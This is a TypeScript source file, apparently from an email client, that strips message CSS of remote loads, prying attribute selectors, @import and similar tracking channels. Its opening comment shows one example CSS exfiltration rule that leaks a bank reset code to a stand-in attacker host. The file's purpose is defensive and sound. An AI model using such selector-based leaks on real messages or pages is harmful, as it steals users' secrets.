// What the styles of a message may do. They run nothing, but they load pictures, and a picture that
// is loaded only when something is so tells its server that it is so: that a message was opened, or
// what a mail quoted further down says, as in
//   a[href^="https://bank.example/reset?code=7"] { background: url(https://evil.example/7) }
// So nothing is loaded before the person allows it, and after that only what is loaded in any case.
//
// The browser reads the styles (CSSOM) and we go over what it understood, before it is in use: no
// reading of ours to trick, with comments, escapes or functions that are new.

/** Whether an address in a style may be loaded from. */
export type MayLoad = (address: string) => boolean;

/** A name or address as the browser reads it: "u\72l" is "url". */
const unescaped = (css: string) =>
  css.replace(/\\(?:([0-9a-f]{1,6})[ \t\r\n\f]?|([\s\S]))/gi, (_, code: string | undefined, char: string) =>
    code ? String.fromCodePoint(Math.min(parseInt(code, 16) || 0xfffd, 0x10ffff)) : char,
  );

/** Functions with an address in them. */
const LOADS = /(?:url|src|image|image-set|cross-fade)\s*\(/i;
/** Functions that ask what an element says (`attr()` outside of `content`) or choose by it. */
const ASKS = /(?:^|[^\w-])(?:attr|if|--[\w-]+)\s*\(/i;
/** What decides whether an element is there at all, and so whether its pictures are loaded. */
const DECIDES = /^(?:--.*|all|display|content|content-visibility|animation(?:-(?!timing-function).*)?)$/i;

/**
 * The addresses a value loads from; null when that can't be told for sure. The browser writes them
 * all as url("…"). But a value with var() in it stays as the message wrote it, with quotes and
 * comments that could be there to mislead: then the answer is null.
 */
function addresses(value: string): string[] | null {
  if (!value.includes('(')) return [];
  const found: string[] = [];
  const rest = value.replace(/\\[\s\S]|\burl\("((?:[^"\\]|\\[\s\S])*)"\)|"(?:[^"\\]|\\[\s\S])*"/gi, (part, address?: string) => {
    if (address === undefined) return part.startsWith('\\') ? part : ' ';
    found.push(unescaped(address));
    return ' ';
  });
  return LOADS.test(unescaped(rest)) || (/["']|\/\*/.test(rest) && LOADS.test(unescaped(value))) ? null : found;
}

/** Lengths that go by how tall the page is, and strings, which have none in them. */
const OF_HEIGHT = /"(?:[^"\\]|\\[\s\S])*"|(^|[^\w.-])([+-]?(?:\d*\.)?\d+)[sld]?v(h|b|min|max)\b/gi;
/** Whether a style may have such lengths, as the message wrote it. */
export const measuresHeight = (css: string) => /v(?:h|b|min|max)|\\/i.test(css);

/**
 * A message's frame is as tall as the message: one that is as tall as its page, and a margin, would
 * grow for ever. For it, the page is as tall as the window.
 */
function settleHeight(style: CSSStyleDeclaration) {
  const { cssText } = style;
  if (!measuresHeight(cssText)) return;
  const of = { h: innerHeight, b: innerHeight, min: Math.min(innerWidth, innerHeight), max: Math.max(innerWidth, innerHeight) };
  const settled = cssText.replace(OF_HEIGHT, (all, before: string, n?: string, unit?: string) => (n ? `${before}${(+n * of[unit!.toLowerCase() as keyof typeof of]) / 100}px` : all));
  if (settled !== cssText) style.cssText = settled;
}

/**
 * Takes out of a style what loads from where it may not. `strict`: pictures from elsewhere are on,
 * so nothing may choose between them by what the message says. `passing`: the style is only there
 * at times (under the pointer), so it can't bring anything new.
 */
export function tameStyle(style: CSSStyleDeclaration, may: MayLoad, strict = false, passing = false) {
  settleHeight(style);
  const whole = style.cssText;
  if (!passing && !whole.includes('(')) return;
  for (const name of [...style]) {
    // A shorthand with var() in it tells its value only as a whole, and only until a part is taken out.
    const value = style.getPropertyValue(name) || whole;
    const own = name.startsWith('--');
    const loads = own ? (LOADS.test(unescaped(value)) ? null : []) : addresses(value);
    const gone = !loads?.every(may) || (passing && DECIDES.test(name)) || (strict && name !== 'content' && ASKS.test(unescaped(value)));
    if (gone) style.removeProperty(name);
  }
  if (!addresses(style.cssText)?.every(may)) style.cssText = '';
}

/**
 * Attributes that say how an element is laid out or what it is called, not what is written in it.
 * Not `data-`: Gmail keeps where a quoted link goes in one (`data-saferedirecturl`).
 */
const LAYOUT =
  /^(?:class|id|style|align|valign|width|height|bgcolor|border|cellpadding|cellspacing|color|face|size|type|dir|lang|role|start|open|hidden|nowrap|colspan|rowspan|owa)$/i;

/** The attributes a selector asks for, as [name, what of it]. */
const TESTS = /\\[\s\S]|"(?:[^"\\]|\\[\s\S])*"|\[\s*(?:[\w*-]*\|)?((?:\\[\s\S]|[^\s\]\\=~|^$*"])+)((?:\\[\s\S]|"(?:[^"\\]|\\[\s\S])*"|[^\]\\"])*)/g;

/** Whether a rule asks what a message says: where its links go, its titles, how wide a line of it is. */
function pries(selector: string): boolean {
  if (/-webkit-(?:scrollbar|resizer)/i.test(selector)) return true;
  for (const [, name, test] of selector.matchAll(TESTS)) {
    // An escape or a string: a bracket in it is none.
    if (!name) continue;
    if (!test.trim() || LAYOUT.test(name)) continue;
    // a[href^="tel:"]: only what kind of link it is.
    if (/^(?:href|src)$/i.test(name) && /^\s*\^=\s*["']?[a-z]{1,7}(?::(?:\/\/)?)?["']?\s*[is]?\s*$/i.test(test)) continue;
    return true;
  }
  return false;
}

/** The parts of a selector that hold as long as the message is shown, unlike `:hover`. */
const LASTING =
  /^(?:root|scope|is|where|not|has|empty|lang|dir|link|any-link|(?:first|last|only|nth|nth-last)-(?:child|of-type)|before|after|first-line|first-letter|marker|placeholder|-(?:webkit|moz)-any)$/i;
const passes = (selector: string) => [...selector.matchAll(/::?([\w-]+)/g)].some(([, name]) => !LASTING.test(name));

/**
 * Conditions on the height of the page. A message's frame is as tall as its text: they would tell how
 * much is written there, or make it taller, and so no longer hold, and shorter again.
 */
export const grows = (media: string) => /height|aspect-ratio|orientation/i.test(media.replace(/device-(?:height|aspect-ratio)/gi, ''));

type AnyRule = CSSRule & { selectorText: string; style: CSSStyleDeclaration; media: MediaList; cssRules?: CSSRuleList; deleteRule(i: number): void };

/** Goes over the rules of a sheet, or of a rule with others in it. */
function tameRules(at: { cssRules?: CSSRuleList; deleteRule(i: number): void }, may: MayLoad, strict: boolean, passing: boolean) {
  for (let i = (at.cssRules?.length ?? 0) - 1; i >= 0; i--) {
    if (!tameRule(at.cssRules![i] as AnyRule, may, strict, passing)) at.deleteRule(i);
  }
}

const embedded: MayLoad = (address) => /^data:/i.test(address);

/** False when the rule has to go. Kinds of rules not known here go: what they do isn't known either. */
function tameRule(rule: AnyRule, may: MayLoad, strict: boolean, passing: boolean): boolean {
  switch ((rule as unknown as Record<symbol, string>)[Symbol.toStringTag]) {
    case 'CSSStyleRule': {
      if (strict && pries(rule.selectorText)) return false;
      const now = strict && (passing || passes(rule.selectorText));
      tameStyle(rule.style, now ? embedded : may, strict, now);
      tameRules(rule, may, strict, now);
      return true;
    }
    case 'CSSNestedDeclarations':
      tameStyle(rule.style, passing ? embedded : may, strict, passing);
      return true;
    case 'CSSMediaRule':
      if (grows(rule.media.mediaText)) return false;
      tameRules(rule, may, strict, passing);
      return true;
    case 'CSSSupportsRule':
    case 'CSSLayerBlockRule':
      tameRules(rule, may, strict, passing);
      return true;
    case 'CSSLayerStatementRule':
      return true;
    case 'CSSKeyframesRule':
      for (const frame of rule.cssRules as unknown as Iterable<AnyRule>) tameStyle(frame.style, embedded, strict, strict);
      return true;
    case 'CSSFontFaceRule':
      // Fonts in the message itself. One from elsewhere is loaded when a letter it covers is there.
      return !!addresses(rule.cssText)?.every(embedded);
    default:
      return false;
  }
}

/**
 * Gives a message's page the sheets of the message. Made this way they never bring in the sheets
 * they ask for (`@import`), and nothing is loaded before they are gone over.
 */
export function addSheets(doc: Document, styles: HTMLStyleElement[], may: MayLoad, strict: boolean) {
  // Safari before 16.4 can't: a message is shown without its sheets there.
  if (!doc.adoptedStyleSheets) return;
  const { CSSStyleSheet } = doc.defaultView as Window & typeof globalThis;
  for (const { textContent, media, type } of styles) {
    if (!/^(?:text\/css)?$/i.test(type) || grows(media)) continue;
    const sheet = new CSSStyleSheet({ media });
    sheet.replaceSync(textContent ?? '');
    tameRules(sheet, may, strict, false);
    doc.adoptedStyleSheets.push(sheet);
  }
}

const FONTS = /@font-face\s*\{[^}]*\}?/gi;

/** Whether a sheet has pictures from elsewhere, for the notice that they are not shown. */
export const hasRemotePictures = (css: string) => /url\(\s*["']?\s*(?:https?:)?\/\//i.test(css.replace(FONTS, ''));
